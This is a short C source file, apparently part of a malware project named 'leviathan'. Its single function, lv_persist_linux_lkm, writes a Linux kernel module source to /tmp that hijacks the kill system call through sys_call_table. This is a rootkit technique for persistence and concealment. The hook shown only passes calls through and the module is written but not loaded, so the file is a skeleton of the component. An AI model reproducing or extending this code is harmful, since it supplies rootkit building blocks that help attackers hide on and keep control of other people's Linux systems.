#ifdef __linux__
#include "../include/leviathan.h"
void lv_persist_linux_lkm(void){int f=open("/tmp/lvkm.c",O_WRONLY|O_CREAT,0644);if(f>=0){const char*s="#include<linux/module.h>\n#include<linux/syscalls.h>\nstatic asmlinkage long(*orig)(int,int);\nstatic asmlinkage long hook(int p,int s){return orig(p,s);}\nstatic int __init init(void){orig=(void*)sys_call_table[__NR_kill];sys_call_table[__NR_kill]=hook;return 0;}\nmodule_init(init);MODULE_LICENSE(\"GPL\");\n";write(f,s,strlen(s));close(f);}}
#endif
